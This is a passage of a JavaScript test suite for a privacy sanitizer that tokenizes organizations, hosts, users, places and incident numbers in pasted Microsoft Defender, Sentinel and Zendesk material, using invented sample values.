    must: [/^https:\/\/(DOMAIN_\d+)\/:x:\/g\/personal\/(USER_\d+)\/SECRET_\d+\?e=Xk9Lm2\nhttps:\/\/\1\/personal\/\2\/_layouts\/15\/onedrive\.aspx\nhttps:\/\/DOMAIN_\d+\/:f:\/s\/Finance\/SECRET_\d+$/] },
  { name: 'G2.2 a file-sharing service\'s link is a public link: it stays whole (Dropbox, WeTransfer, Google Drive)',
    input: 'https://www.dropbox.com/scl/fi/a1b2c3d4e5f6g7h8i9j0k/report.pdf?rlkey=abc123def456&dl=0\nhttps://wetransfer.com/downloads/a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6\nhttps://drive.google.com/file/d/1aB2cD3eF4gH5iJ6kL7mN8oP9qR0sT1uV/view', exact: true },
  { name: 'G2.3 a Signer, Publisher or certificate issuer field naming a well-known software vendor or certificate authority: readable, legal suffix or not; any other company there (the customer\'s own signing certificate, known or not) is still ORG (independent review of 1.15.9)',
    input: 'Signer: Google LLC\nSigner: Microsoft Windows Publisher\nPublisher: Adobe Inc.\nCertificate issuer: DigiCert Inc\nCustomer: Northwind Traders\nSigner: Northwind Traders Ltd\nPublisher: Fabrikam Robotics Ltd.',
    gone: ['Northwind', 'Fabrikam'], keep: ['Signer: Google LLC', 'Signer: Microsoft Windows Publisher', 'Publisher: Adobe Inc.', 'Certificate issuer: DigiCert Inc'], must: [/Signer: (ORG_\d+) Ltd\nPublisher: ORG_\d+ Ltd\.$/] },
  { name: 'G2.4 an internet message id (<id@host>) is one GUID token inside its brackets, not a USER (an address): the same id, the same token',
    input: 'InternetMessageId: <CAB1234abcd@mail.contoso.example>\nInternet Message Id: <2026112209.ABCDEF@northwind.example>\nMessage-ID: <abc123@fabrikam.example>\nIn-Reply-To: <abc123@fabrikam.example>\n"internetMessageId": "<xyz789@fabrikam.example>"',
    gone: ['CAB1234abcd', 'mail.contoso.example', 'ABCDEF', 'northwind.example', 'abc123', 'xyz789'],
    must: [/^InternetMessageId: <GUID_\d+>\nInternet Message Id: <GUID_\d+>\nMessage-ID: <(GUID_\d+)>\nIn-Reply-To: <\1>\n"internetMessageId": "<GUID_\d+>"$/], mustNot: [/USER_/] },
  { name: 'G2.5 a storage account or a key vault after its label is CLOUD, as in an ARM path (1.13.7), not a user ("account:" was read alone)',
    input: 'Storage account: nwtradersprodsa01\nKey vault: kv-northwind-prod\n/subscriptions/11112222-3333-4444-5555-666677778888/resourceGroups/rg-demo/providers/Microsoft.Storage/storageAccounts/nwtradersprodsa01',
    gone: ['nwtradersprodsa01', 'kv-northwind-prod'], must: [/^Storage account: (CLOUD_\d+)\nKey vault: CLOUD_\d+\n\/subscriptions\/GUID_\d+\/resourceGroups\/(?:CLOUD|HOST)_\d+\/providers\/Microsoft\.Storage\/storageAccounts\/\1$/], mustNot: [/USER_/] },
  { name: 'G2.4 near miss: an address in angle brackets after a name is still USER',
    input: 'From: Dana Levi <dana.levi@northwind.example>', must: [/^From: NAME_\d+ <USER_\d+>$/] },
  // 3. Inconsistent tokens.
  // 3.1 "The same domain got several DOMAIN tokens": mail.contoso.com, vpn.contoso.com and contoso.com are three DOMAIN tokens by the
  //     rule of 8 Nov 2026 (a name under the domain with no server-shaped first label stays one DOMAIN token, fixture "G1 names under the
  //     domain…"). Not changed here: "mail.DOMAIN_01" would be a new output shape, so it is a question "For Naor" (releases/1.15.9/NOTES.md).
  // The independent review of 1.15.9 (23 Nov 2026), each finding fixed with a case here; "r" in their names.
  { name: 'G4.1r a label after a literal \\n inside a JSON string takes its value only: the JSON stays valid (the quote and the brace were in the DOMAIN value); a literal \\t between a label and its value stays outside the token',
    input: '{"a":"x\\nDomain: contoso.example", "b": 1}\n{"title":"Suspicious logon","description":"Account: jroe\\nDevice: ws-fin-07\\nDomain: corp.contoso.example"}\nA: x\\nDomain:\\tcontoso.example\\nB: y\nUser:\\tjroe\\nHost:\\tws-fin-07\\nDomain:\\tcorp.contoso.example',
    gone: ['contoso.example', 'jroe', 'ws-fin-07'], keep: ['", "b": 1}', '"title":"Suspicious logon"', 'A: x\\nDomain:\\tDOMAIN_', '\\nB: y', 'User:\\tUSER_', 'Host:\\tHOST_'],
    check: (out) => { const l = out.split('\n'); try { JSON.parse(l[0]); JSON.parse(l[1]); } catch (e) { return 'JSON invalid: ' + e.message; } return ''; } },
  { name: 'G1.11r a signature\'s city after the street and the postal code is still GEO (it was readable beside the ZIP token); a company line between the name and the address, and an address right under a name alone, are read',
    input: 'Kind regards,\nDana Levi\n12 Rothschild Blvd., Tel Aviv 6688112\n+972-3-555-0100\n\nBest regards,\nJohn Roe\nNorthwind Traders\n1 Main Street, Suite 400, Springfield, IL 62704\n\nAvi Peretz\n45 Herzl St, Haifa 3303001',
    gone: ['Rothschild', 'Tel Aviv', '6688112', 'Main Street', '62704', 'Herzl', 'Haifa', '3303001'],
    must: [/\nNAME_\d+\nADDRESS_\d+, GEO_\d+ ZIP_\d+\nPHONE_\d+\n/, /\nNAME_\d+\nORG_\d+\nADDRESS_\d+, Springfield, IL ZIP_\d+\n/, /\nNAME_\d+\nADDRESS_\d+, GEO_\d+ ZIP_\d+$/] },
  { name: 'G1.11r near miss: a log row with pipes is no footer',
    input: 'Error | Code 500 | 12 Rothschild Blvd\nSeverity | High | Open', exact: true },
  { name: 'G1.8r query filters: in~, !in, single-quoted literals and a UPN column (AccountUpn) with an account value',
    input: '| where DeviceName in~ ("ws01", "ws02")\n| where DeviceName !in ("ws03")\n| where AccountName == \'jroe\'\n| where AccountUpn =~ "tshaked"\n| where AccountUpn endswith "@contoso.com"',
    gone: ['ws01', 'ws02', 'ws03', 'jroe', 'tshaked', 'contoso'], must: [/in~ \("HOST_\d+", "HOST_\d+"\)\n\| where DeviceName !in \("HOST_\d+"\)\n\| where AccountName == 'USER_\d+'\n\| where AccountUpn =~ "USER_\d+"\n\| where AccountUpn endswith "@DOMAIN_\d+"$/] },
  { name: 'G1.5r a first name with ø, ü or í alone after a greeting is a name (the one-word path folds it too)',
    input: 'Hej Søren,\nTak.\nHallo Jürgen,\nHola María,', gone: ['Søren', 'Jürgen', 'María'], must: [/^Hej NAME_\d+,\nTak\.\nHallo NAME_\d+,\nHola NAME_\d+,$/] },
  { name: 'G1.9r a device named after its owner under a JSON device key too',
    input: '{"Device":"tshaked-mbp","DeviceName":"dana_laptop","Model":"MacBook Pro"}', gone: ['tshaked', 'dana_laptop'], keep: ['"Model":"MacBook Pro"'], must: [/^\{"Device":"HOST_\d+","DeviceName":"HOST_\d+","Model":"MacBook Pro"\}$/] },
  { name: 'G1.8r near misses: Entra\'s tenant aliases and placeholders stay, a company after Tenant: is the organization\'s (one token), "Storage account: not configured" is no name',
    input: 'tenant: default\ntenant: consumers\ntenant: common\n$tenant = "multi"\nTenant: Northwind Traders Ltd\nStorage account: not configured', gone: ['Northwind'],
    must: [/^tenant: default\ntenant: consumers\ntenant: common\n\$tenant = "multi"\nTenant: ORG_\d+ Ltd\nStorage account: not configured$/] },
  { name: 'G1.3r the same case pasted twice gives the same output (the bare handle, a key of the case after the first paste, keeps its token; a second run gave the person\'s token)',
    pre: ['Logged on: CONTOSO\\fiona.romero\nMail from fiona.romero@contoso.example (Fiona Romero)\nexplorer.exe (fiona.romero) started'],
    input: 'Logged on: CONTOSO\\fiona.romero\nMail from fiona.romero@contoso.example (Fiona Romero)\nexplorer.exe (fiona.romero) started',
    gone: ['fiona', 'romero'], must: [/^Logged on: DOMAIN_\d+\\(USER_\d+)\nMail from USER_\d+ \(NAME_\d+\)\nexplorer\.exe \(\1\) started$/],
    check: (out, rows) => { const h = rows.find(r => r.key === 'fiona.romero'); return h && h.token.startsWith('USER_') ? '' : 'handle row: ' + JSON.stringify(h); } },
  { name: 'G3.1 as it is: a server name under the domain is HOST.DOMAIN; a subdomain with no server-shaped first label stays one DOMAIN token (the open question)',
    input: 'DnsDomain: corp.northwind.com\nHost: ws-fin-042.corp.northwind.com\nemea.corp.northwind.com', gone: ['northwind', 'ws-fin-042'], must: [/^DnsDomain: (DOMAIN_\d+)\nHost: HOST_\d+\.\1\nDOMAIN_\d+$/] },
];

// Naor's answers of 24 Nov 2026 to the questions of 1.15.10 (1.15.11), the list ANSWERS_1124. Every value is invented.
const ANSWERS_1124 = [
  // Question 2: a Zendesk ticket number always stays readable, also when it equals an incident number of the same paste; the incident
  // number is ID_REF.
  { name: 'A2 a Zendesk ticket number equal to an incident number of the paste stays readable (after Ticket, Zendesk, Zendesk ticket, a ticket number label, a Zendesk ticket table\'s ID column); the incident is ID_REF',
    input: 'Sentinel incident 4711 was merged.\nZendesk ticket #4711 tracks it.\nTicket #4711 was updated.\nZendesk #4711\nTicket number: 4711\nSee incident #4711.\n\nID\tSubject\tRequester\tAssignee\n#4711\tSuspicious sign-in\tIT\tSOC T2',
    must: [/^Sentinel incident (ID_REF_\d+) was merged\.\nZendesk ticket #4711 tracks it\.\nTicket #4711 was updated\.\nZendesk #4711\nTicket number: 4711\nSee incident #\1\.\n\nID\tSubject\tRequester\tAssignee\n#4711\tSuspicious sign-in\tIT\tSOC T2$/] },
  { name: 'A2n near misses: the incident number in its own contexts stays ID_REF beside a ticket (#, IncidentNumber, a similar incidents list, a Defender link)',
    input: 'Zendesk ticket #4711\nDefender incident 4711\nIncidentNumber: 4711\nSimilar incidents\n#4711 Suspicious sign-in\nhttps://security.microsoft.com/incidents/4711',
    must: [/^Zendesk ticket #4711\nDefender incident (ID_REF_\d+)\nIncidentNumber: \1\nSimilar incidents\n#\1 Suspicious sign-in\nhttps:\/\/security\.microsoft\.com\/incidents\/\1$/] },
  // Question 3: an Azure resource group is CLOUD in an encoded ARM id as in a plain path: one value, one token.
  { name: 'A3 a resource group is one CLOUD token in a Sentinel link\'s encoded ARM id and in the plain path, in either order',
    input: 'https://portal.azure.com/#view/Microsoft_Azure_Security_Insights/IncidentPage/incidentArmId/%2Fsubscriptions%2F11111111-2222-3333-4444-555555555555%2FresourceGroups%2Frg-contoso-sentinel%2Fproviders%2FMicrosoft.OperationalInsights%2Fworkspaces%2Flaw-contoso-sec\n/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg-contoso-sentinel/providers/Microsoft.OperationalInsights/workspaces/law-contoso-sec',
    gone: ['rg-contoso-sentinel', 'law-contoso-sec'], mustNot: [/resourceGroups(?:%2F|\/)HOST_/],
    must: [/%2FresourceGroups%2F(CLOUD_\d+)%2F[^]*\/resourceGroups\/\1\//], roundTrip: true },
  { name: 'A3 the plain path first, then the encoded link',
    input: '/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg-fabrikam-soc/providers/Microsoft.OperationalInsights/workspaces/law-fabrikam\nhttps://portal.azure.com#@11111111-2222-3333-4444-555555555555/blade/Microsoft_OperationsManagementSuite_Workspace/Logs.ReactView/resourceId/%2Fsubscriptions%2F11111111-2222-3333-4444-555555555555%2FresourceGroups%2Frg-fabrikam-soc%2Fproviders%2FMicrosoft.OperationalInsights%2Fworkspaces%2Flaw-fabrikam',
    gone: ['rg-fabrikam-soc'], must: [/\/resourceGroups\/(CLOUD_\d+)\/[^]*%2FresourceGroups%2F\1%2F/], roundTrip: true },
  // The independent review of 1.15.11 (24 Nov 2026), each finding fixed with a case here; "r" in their names.
  { name: 'A2r a ticket label with punctuation, a list of tickets and a Zendesk ticket\'s status title keep the number readable beside an equal incident number',
    input: 'Sentinel incident 4711.\nTicket: #4711\nTicket ID: #4711\nZendesk ticket: #4711\nZendesk: #4711\nTicket - #4711\nTicket (#4711)\nZendesk ticket number: #4711\nZendesk tickets #4712 and #4711\nMicrosoft Defender XDR · Pending Incident #4711\nthe ticket for incident #4711',
    must: [/^Sentinel incident (ID_REF_\d+)\.\nTicket: #4711\nTicket ID: #4711\nZendesk ticket: #4711\nZendesk: #4711\nTicket - #4711\nTicket \(#4711\)\nZendesk ticket number: #4711\nZendesk tickets #4712 and #4711\nMicrosoft Defender XDR · Pending Incident #4711\nthe ticket for incident #\1$/] },
  { name: 'A2r a Zendesk ticket table as CSV, as markdown, with its ID column not first, and long: every ID cell stays',
    input: 'Sentinel incident 4711 was raised.\nID,Subject,Requester,Status\n#4711,Suspicious sign-in,IT,Open\n\n| ID | Subject | Requester |\n|---|---|---|\n| #4711 | x | y |\n\nStatus\tID\tSubject\tRequester\nOpen\t#4711\tx\ty\n\nID\tSubject\tRequester\n' + Array.from({ length: 450 }, (_, i) => '#' + (104000 + i) + '\tSign-in\tIT').join('\n') + '\n\nSentinel incident 104449 was raised.',
    check: out => (/ID_REF_\d+,Suspicious|\| ID_REF_|\tID_REF_\d+\tx|#ID_REF_/.test(out) ? 'a ticket cell became ID_REF' : !/^Sentinel incident ID_REF_\d+ was raised\./.test(out) || !/Sentinel incident ID_REF_\d+ was raised\.$/.test(out) ? 'the incidents are not ID_REF' : '') },
  { name: 'A3r a resource group named with a word of the protected vocabulary or a number alone stays a host\'s token there, never swept as CLOUD into prose',
    input: 'https://portal.azure.com/#@11111111-2222-3333-4444-555555555555/blade/Microsoft_Azure_Monitoring_Logs/LogsBlade/resourceId/%2Fsubscriptions%2F11111111-2222-3333-4444-555555555555%2FresourceGroups%2FSentinel%2Fproviders%2FMicrosoft.OperationalInsights%2Fworkspaces%2Flaw-fabrikam\nMicrosoft Sentinel incident raised by the SOC.\nhttps://portal.azure.com/#@11111111-2222-3333-4444-555555555555/blade/Microsoft_Azure_Monitoring_Logs/LogsBlade/resourceId/%2Fsubscriptions%2F11111111-2222-3333-4444-555555555555%2FresourceGroups%2F4625%2Fproviders%2FMicrosoft.OperationalInsights%2Fworkspaces%2Flaw-fabrikam\nEventID 4625 failed logon.',
    keep: ['Microsoft Sentinel incident raised by the SOC.', 'EventID 4625 failed logon.'], mustNot: [/resourceGroups%2FCLOUD_/] },   // the workspace is CLOUD since 1.15.12 (gaps of 27 Nov 2026, A2)
];

// Gaps of 24 Nov 2026 (the "Sanitizer:" notes from daily use on 1.15.9, 26 items), the list GAPS_1124. Every value
// is synthetic (Contoso, Fabrikam, Northwind and their kin). The numbers are the notes' own: 1 to 14 real values left readable, 15 to 19
// wrong token types, 20 to 22 inconsistent tokens, 23 to 26 broken structure. Naor's decisions of 24 Nov 2026: an application's name
// keeps its own words and only the organization in it is a token (item 4, no new prefix); a Sentinel or Defender incident number is
// ID_REF wherever it stands, the SOC's own Zendesk ticket numbers stay readable (item 14); a job title stays readable (item 10, decision
// 5 of 6 Nov 2026 kept). "n" in a name marks a near miss.
const GAPS_1124 = [
  // 1. The organization in a portal's header or browser title ("<Product> | <Org>"), then everywhere: the Owner field, a closing
  //    comment, a ticket header. A legal suffix (e.V., GmbH) makes a value a company, never a person.
  { name: 'N1 "<Product> | <Org>" in a portal header or a browser title: the organization is ORG, also in the Owner field and the closing comment (a brand alone too, the users\' domain saying it is the customer\'s); never NAME',
    input: 'Microsoft Defender | Contoso Pflege e.V.\nIncidents\nOwner: Contoso Pflege e.V.\nImpacted user: jdoe@contoso.de\nReason for closing: Benign positive - transferred to the Contoso MDR ecosystem', // allow-real-looking
    gone: ['Contoso', 'Pflege'], mustNot: [/NAME_/],
    must: [/^Microsoft Defender \| (ORG_\d+) e\.V\.\nIncidents\nOwner: \1 e\.V\.\nImpacted user: USER_\d+\nReason for closing: Benign positive - transferred to the ORG_\d+ MDR ecosystem$/], roundTrip: true },
  { name: 'N1r (review) a company\'s name alone keeps its one token, never its brand\'s and a readable word ("Northwind Traders reported" beside "Northwind Traders GmbH"); a first word that no domain names (Klinikum, Deutsche) is no brand',
    input: 'Microsoft Defender | Northwind Traders GmbH\nUser: jdoe@northwind.de\nNorthwind Traders reported the alert.\nThe Northwind helpdesk confirmed.\nMicrosoft Sentinel | Klinikum Musterstadt GmbH\nDas Klinikum Musterstadt meldet. Ein anderes Klinikum auch.\nMicrosoft Entra admin center | Deutsche Musterbank AG\nDie deutsche Sprache. Deutsche Telekom.', // allow-real-looking
    gone: ['Northwind', 'Musterstadt', 'Musterbank'], keep: [' Traders reported'.slice(0, 0), 'Ein anderes Klinikum auch.', 'Die deutsche Sprache. Deutsche Telekom.'],
    must: [/\nUser: USER_\d+\n(ORG_\d+) reported the alert\.\nThe ORG_\d+ helpdesk confirmed\./, /\nDas (ORG_\d+) meldet\./], mustNot: [/ORG_\d+ Traders/, /ORG_\d+ Musterstadt/] },
  { name: 'N1r (review) German legal forms (gGmbH, eG, AöR) are suffixes: the company\'s name alone in prose takes its token; a folder named after the brand (contoso-booking, contoso-data) is ORG; a Watch List term inside a site folder keeps the path readable',
    input: 'Microsoft Defender | Landkreis Musterberg AöR\nDer Landkreis Musterberg meldet.\nMicrosoft Defender | Contoso Pflege gGmbH\nContoso Pflege reported.\n/var/www/site1/wp-content/plugins/contoso-booking/x.php\nShare: \\\\fs01\\contoso-data\nMicrosoft Defender | Volksbank Musterstadt eG\nPhishing from Volksbank and Sparkasse. Volksbank Musterstadt reported.',
    gone: ['Musterberg', 'Contoso', 'contoso', 'Musterstadt'], keep: [' AöR\n', ' gGmbH\n', ' eG\n', 'Phishing from Volksbank and Sparkasse.', '/wp-content/plugins/', '-booking/x.php', '-data'],
    must: [/^Microsoft Defender \| (ORG_\d+) AöR\nDer \1 meldet\.\nMicrosoft Defender \| (ORG_\d+) gGmbH\n\2 reported\./] },
  { name: 'N1r (review) a Watch List term inside a web site\'s folder name: the rest of the path stays a readable path, never one SECRET',
    terms: 'Contoso = ORG', input: '/var/www/contoso-pflege/wp-content/plugins/contoso-pflege-kalender/kalender.php\n/var/www/contoso-pflege/wp-content/themes/twentytwenty/a.php',
    gone: ['contoso'], mustNot: [/SECRET_/], must: [/^\/var\/www\/ORG_\d+-pflege\/wp-content\/plugins\/ORG_\d+-pflege-kalender\/kalender\.php\n/] },
  { name: 'N1r (review) a Log Analytics workspace in a bare ARM path is a token, as in a portal link',
    input: '/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg-contoso-sentinel/providers/Microsoft.OperationalInsights/workspaces/law-contoso-sec/providers/Microsoft.SecurityInsights/Incidents/aaaabbbb-cccc-dddd-eeee-ffff00001111',
    gone: ['law-contoso-sec', 'rg-contoso-sentinel'], keep: ['/providers/Microsoft.OperationalInsights/workspaces/', '/providers/Microsoft.SecurityInsights/Incidents/'], roundTrip: true },
  { name: 'N1r (review) a page or a tool after the pipe in sentence case or with a page word, and a person, are no organization',
    input: 'Microsoft Purview | Data loss prevention\nMicrosoft Defender | Vulnerability management\nMicrosoft Defender | Attack simulation training\nMicrosoft Defender | Custom detection rules\nMicrosoft Defender | Review submissions\nMicrosoft Defender | Tenant Allow/Block Lists\nMicrosoft Defender | Jane Doe', mustNot: [/ORG_/] },
  { name: 'N1 the other portals and the browser title\'s shape ("<Page> - <Product> | <Org>")',
    input: 'Incidents - Microsoft Defender | Northwind Traders GmbH\nMicrosoft Sentinel | Fabrikam Logistik AG\nMicrosoft Entra admin center | Wingtip Toys Ltd',
    gone: ['Northwind', 'Fabrikam', 'Wingtip'], mustNot: [/NAME_/],
    must: [/^Incidents - Microsoft Defender \| ORG_\d+ GmbH\nMicrosoft Sentinel \| ORG_\d+ AG\nMicrosoft Entra admin center \| ORG_\d+ Ltd$/] },
  { name: 'N1n near misses: a page or a section after the pipe, the product after it, a pipe in a log row stay as written',
    input: 'Microsoft Defender | Advanced hunting\nMicrosoft Sentinel | Overview\nSettings | Microsoft Defender\nMicrosoft Defender | Incidents & alerts\nSeverity | High | Microsoft Defender', exact: true },
  { name: 'N1 a ticket header and a requester line whose company has a legal suffix: ORG, never a person (it was NAME)',
    input: 'Contoso Pflege e.V. - Suspicious sign-in from an unfamiliar location\nRequester: Contoso Pflege e.V. - IT\nConversation log\nContoso Pflege e.V.\nHi team, the user is fine.',
    gone: ['Contoso', 'Pflege'], mustNot: [/NAME_/], must: [/^(ORG_\d+) e\.V\. - Suspicious sign-in from an unfamiliar location\nRequester: \1 e\.V\. - IT\nConversation log\n\1 e\.V\.\n/] },
  { name: 'N1 a Sentinel incident link with its ARM id %2F-encoded after incidentArmId: the subscription, the resource group and the workspace are tokens, as after resourceId',
    input: 'https://portal.azure.com/#view/Microsoft_Azure_Security_Insights/IncidentPage/incidentArmId/%2Fsubscriptions%2F1b2c3d4e-1111-4222-8333-444455556666%2FresourceGroups%2Frg-contosopflege-soc%2Fproviders%2FMicrosoft.OperationalInsights%2Fworkspaces%2Flaw-contoso%2Fproviders%2FMicrosoft.SecurityInsights%2FIncidents%2F2b3c4d5e-2222-4333-9444-555566667777',
    gone: ['1b2c3d4e-1111-4222-8333-444455556666', 'rg-contosopflege-soc', 'law-contoso', '2b3c4d5e-2222-4333-9444-555566667777'], // allow-real-looking
    keep: ['/#view/Microsoft_Azure_Security_Insights/IncidentPage/incidentArmId/%2Fsubscriptions%2F', '%2FresourceGroups%2F', '%2Fproviders%2FMicrosoft.OperationalInsights%2Fworkspaces%2F', '%2Fproviders%2FMicrosoft.SecurityInsights%2FIncidents%2F'],
    must: [/%2Fsubscriptions%2FGUID_\d+%2FresourceGroups%2FCLOUD_\d+%2Fproviders%2FMicrosoft\.OperationalInsights%2Fworkspaces%2FCLOUD_\d+%2Fproviders%2FMicrosoft\.SecurityInsights%2FIncidents%2FGUID_\d+$/], mustNot: [/%(?:HOST|GUID)_\d+/], roundTrip: true },
  // 2. A host with a random-looking lower-case name in Sentinel's Entities list: the name on its line and its type on the next, or the
  //    two glued by the copy; a plural header's list. The type decides the token.
  { name: 'N2 Sentinel\'s Entities list, the name then its type on the next line: a host is HOST, an account USER, a person NAME',
    input: 'Entities\nltq9x2vbnm\nHost\nsrvq7h3k\nHost\njdoe\nAccount\nJane Roe\nAccount\n10.1.2.3\nIP', // allow-real-looking
    gone: ['ltq9x2vbnm', 'srvq7h3k', 'jdoe', 'Jane', 'Roe', '10.1.2.3'], // allow-real-looking
    must: [/^Entities\nHOST_\d+\nHost\nHOST_\d+\nHost\nUSER_\d+\nAccount\nNAME_\d+\nAccount\nIP_INT_\d+\nIP$/], roundTrip: true },
  { name: 'N2 the name glued to its type by the copy ("ltq9x2vbnmHost", "jdoeAccount"): the name is a token, the type stays',
    input: 'Entities (4)\nltq9x2vbnmHost\njdoeAccount\nJane RoeAccount\nCONTOSO\\bwongAccount',
    gone: ['ltq9x2vbnm', 'jdoe', 'Jane', 'Roe', 'bwong'],
    must: [/^Entities \(4\)\nHOST_\d+Host\nUSER_\d+Account\nNAME_\d+Account\nDOMAIN_\d+\\USER_\d+Account$/], roundTrip: true },
  { name: 'N2 a list under a plural header (Accounts, Hosts, Devices) and a type and its value on one line with a tab',
    input: 'Accounts\njdoe\nasmith\nHosts\nltq9x2vbnm\nsrvq7h3k\n\nEntities\nAccount\tbwong\nHost\twkq4n8zt\nIP\t10.1.2.4', // allow-real-looking
    gone: ['jdoe', 'asmith', 'ltq9x2vbnm', 'srvq7h3k', 'bwong', 'wkq4n8zt', '10.1.2.4'], // allow-real-looking
    must: [/^Accounts\nUSER_\d+\nUSER_\d+\nHosts\nHOST_\d+\nHOST_\d+\n\nEntities\nAccount\tUSER_\d+\nHost\tHOST_\d+\nIP\tIP_INT_\d+$/] },
  { name: 'N2n near misses: a list of everyday words or of product names under the same headers stays; the header itself stays',
    input: 'Accounts\nDisabled\nEnabled\nHosts\nWindows\nLinux\n\nEntities\nAccount\tnone\nHost\tunknown', exact: true },
  { name: 'N2r (review) a machine account keeps its $ and its device\'s token; a host with its domain and an IP glued to their types; ordinary words under a plural header stay',
    input: 'Entities\nWS-FIN-07$\nAccount\nWS-FIN-07\nHost\n\nHost: ws-fin-08.contoso.local\nEntities\nws-fin-08.contoso.localHost\n10.1.2.3IP\n\nHosts\nOverview\nRemediation\nAccounts\nPayable\nReceivable', // allow-real-looking
    gone: ['WS-FIN-07', 'ws-fin-08', '10.1.2.3'], keep: ['\nHosts\nOverview\nRemediation\nAccounts\nPayable\nReceivable'], // allow-real-looking
    must: [/^Entities\n(HOST_\d+)\$\nAccount\n\1\nHost\n\nHost: (HOST_\d+\.DOMAIN_\d+)\nEntities\n\2Host\nIP_INT_\d+IP\n/] },
  // 3. A host whose name starts with the organization: the whole name is one HOST token, also with the organization on the Watch List.
  { name: 'N3 a host named after the organization, the organization on the Watch List: the whole host is HOST (it was ORG_01-ITREQUEST), the organization alone still ORG',
    terms: 'Contoso = ORG',
    input: 'HostName: CONTOSO-ITREQUEST\nId: computer contoso-itrequest\nComputer: Contoso-ITRequest\nThe Contoso helpdesk was told.',
    gone: ['Contoso', 'ITREQUEST'], must: [/^HostName: (HOST_\d+)\nId: computer \1\nComputer: \1\nThe ORG_\d+ helpdesk was told\.$/] },
  { name: 'N3 a host named after an organization the portal header names',
    input: 'Microsoft Defender | Contoso\nHostName: CONTOSO-ITREQUEST\nEntities - 2, HostName:CONTOSO-ITREQUEST, Id:computer contoso-itrequest, Type:host',
    gone: ['Contoso', 'ITREQUEST'], must: [/^Microsoft Defender \| ORG_\d+\nHostName: (HOST_\d+)\nEntities - 2, HostName:\1, Id:computer \1, Type:host$/] },
  { name: 'N3r (review) a host field the readers leave to the detectors keeps the host whole when the organization is on the Watch List: Computer:, a JSON "Computer", a Computer column, host=; a JSON "Computer" in capitals is a host without one too',
    terms: 'Contoso = ORG', input: 'Computer: CONTOSO-ITREQUEST\n{"Computer":"CONTOSO-DC01","EventID":4624}\nComputer,EventID\nCONTOSO-FS01,4624\n\nhost=CONTOSO-WEB01 src=10.1.2.3\nThe Contoso helpdesk.', // allow-real-looking
    gone: ['CONTOSO', 'Contoso'], mustNot: [/ORG_\d+-/], must: [/^Computer: HOST_\d+\n\{"Computer":"HOST_\d+","EventID":4624\}\nComputer,EventID\nHOST_\d+,4624\n\nhost=HOST_\d+ src=IP_INT_\d+\nThe ORG_\d+ helpdesk\.$/] },
  { name: 'N3r (review) a JSON "Computer" key in capitals with a dash, no Watch List',
    input: '{"Computer": "FABRIKAM-ITREQUEST", "EventID": 4624}', gone: ['FABRIKAM'], must: [/"Computer": "HOST_\d+"/] },
  // 4. An application's display name that names the customer: the organization in it is ORG (Naor, 24 Nov 2026: no new prefix).
  { name: 'N4 AppDisplayName: the organization in an application\'s name is ORG once a header or a label names it; the rest of the name and a vendor\'s or Microsoft\'s application stay',
    input: 'Microsoft Defender | Contoso\nTimeGenerated\tUserPrincipalName\tAppDisplayName\tResultType\n2026-11-24 09:14\tjdoe@contoso.de\tContoso-Entra-Anmeldung\t0\n2026-11-24 09:15\tjdoe@contoso.de\tContoso Portal SSO\t0\n2026-11-24 09:16\tjdoe@contoso.de\tMicrosoft Teams\t0\n2026-11-24 09:17\tjdoe@contoso.de\tOkta Verify\t0\nClose note: the user signed in to Contoso Portal SSO from a new device.', // allow-real-looking
    gone: ['Contoso', 'jdoe'], keep: ['-Entra-Anmeldung\t0', ' Portal SSO\t0', '\tMicrosoft Teams\t0', '\tOkta Verify\t0'],
    must: [/\t(ORG_\d+)-Entra-Anmeldung\t0\n.*\t\1 Portal SSO\t0\n/, /signed in to ORG_\d+ Portal SSO from/] },
  { name: 'N4 with no header: an application name whose first word is the label of the users\' own domain is the organization',
    input: 'UserPrincipalName\tAppDisplayName\njdoe@contoso.de\tContoso-Entra-Anmeldung\njdoe@contoso.de\tContoso Portal SSO\njdoe@contoso.de\tOffice 365 Exchange Online', // allow-real-looking
    gone: ['Contoso'], keep: ['-Entra-Anmeldung\n', ' Portal SSO\n', 'Office 365 Exchange Online'], must: [/\n(?:USER_\d+)\t(ORG_\d+)-Entra-Anmeldung\nUSER_\d+\t\1 Portal SSO\n/] },
  // 5. A sign-in location at town level: the town and the district are GEO, the region and the country stay.
  { name: 'N5 Sign-in location: town (district), region, country: the town and the district are GEO, the region and the country stay',
    input: 'Sign-in location: Kleinstadt (Musterkreis), Baden-Wuerttemberg, DE\nLocation: Kleinstadt, Baden-Wuerttemberg, DE\nLast sign-in location: Dorfhausen, Bayern, Germany',
    gone: ['Kleinstadt', 'Musterkreis', 'Dorfhausen'], keep: [', Baden-Wuerttemberg, DE', ', Bayern, Germany'],
    must: [/^Sign-in location: (GEO_\d+) \((GEO_\d+)\), Baden-Wuerttemberg, DE\nLocation: \1, Baden-Wuerttemberg, DE\nLast sign-in location: GEO_\d+, Bayern, Germany$/], roundTrip: true },
  { name: 'N5n near misses: a location that is a country or a region only, "Unknown", and a location field of another kind stay',
    input: 'Sign-in location: DE\nLocation: Germany\nLocation: Unknown\nLocation: Baden-Wuerttemberg, DE\nStorage location: West Europe', exact: true },
  { name: 'N5r (review) a sign-in location on the line after its label; a place of everyday or product words is no town',
    input: 'Location\nKleinstadt (Musterkreis), Baden-Wuerttemberg, DE\nLocation: Server room (Basement), Main building, DE\nSign-in location: Microsoft Azure (Cloud), Virginia, US',
    gone: ['Kleinstadt', 'Musterkreis'], keep: ['Server room (Basement), Main building, DE', 'Microsoft Azure (Cloud), Virginia, US', 'Baden-Wuerttemberg, DE'] },
  // 6. A Zendesk ticket search table: the assignee is a person; a requester that is a site of the customer is the organization and the place.
  { name: 'N6 a ticket search table: the Assignee is NAME, a Requester that is the customer\'s site is ORG and GEO (the place was readable or a surname)',
    input: 'ID\tSubject\tRequester\tAssignee\tUpdated\n#12345\tSuspicious sign-in\tContoso Oslo IT\tJane Doe\t2 hours ago\n#12346\tMalware alert\tContoso Bergen Office\tMarta Nilsen\t3 hours ago\nRequester: Contoso Oslo IT\nAssignee: Jane Doe',
    gone: ['Contoso', 'Oslo', 'Bergen', 'Jane', 'Doe', 'Marta', 'Nilsen'], keep: ['#12345\tSuspicious sign-in\t', '#12346\tMalware alert\t', ' IT\t', ' Office\t'],
    mustNot: [/NAME_\d+ (?:IT|Office)/],
